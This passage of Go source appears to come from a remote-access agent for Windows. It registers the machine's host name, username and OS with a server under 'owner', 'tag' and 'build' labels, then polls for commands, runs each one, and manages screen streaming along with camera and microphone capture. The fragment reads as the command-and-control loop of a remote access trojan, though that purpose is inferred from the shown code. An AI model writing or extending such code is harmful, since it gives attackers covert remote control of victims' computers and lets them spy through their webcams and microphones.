		osName := "windows " + os.Getenv("PROCESSOR_ARCHITECTURE")
		user := os.Getenv("USERNAME")
		res, err := post("/api/agent/register", map[string]any{
			"id": getID(), "host": host, "os": osName, "user": user, "owner": owner, "tag": tag, "build": build,
		})
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}
		var reg struct {
			ID string `json:"id"`
			IP string `json:"ip"`
		}
		json.Unmarshal(res, &reg)
		if reg.ID == "" {
			time.Sleep(5 * time.Second)
			continue
		}
		setID(reg.ID)
		go announce(reg.IP)

		for {
			res, err := post("/api/agent/poll", map[string]any{"id": getID(), "tag": tag})
			if err != nil {
				streamOn.Store(false)
				time.Sleep(2 * time.Second)
				continue
			}
			var pr pollResp
			if json.Unmarshal(res, &pr) != nil || pr.Error == "unknown" {
				break
			}
			for _, c := range pr.Commands {
				go handle(c)
			}
			streamOn.Store(pr.Stream)
			if pr.Scale > 0 {
				streamScale.Store(int32(pr.Scale))
			}
			if pr.Stream {
				time.Sleep(35 * time.Millisecond)
			} else {
				time.Sleep(250 * time.Millisecond)
			}
		}
		streamOn.Store(false)
		camStop()
		micStop()
		time.Sleep(2 * time.Second)
	}
}
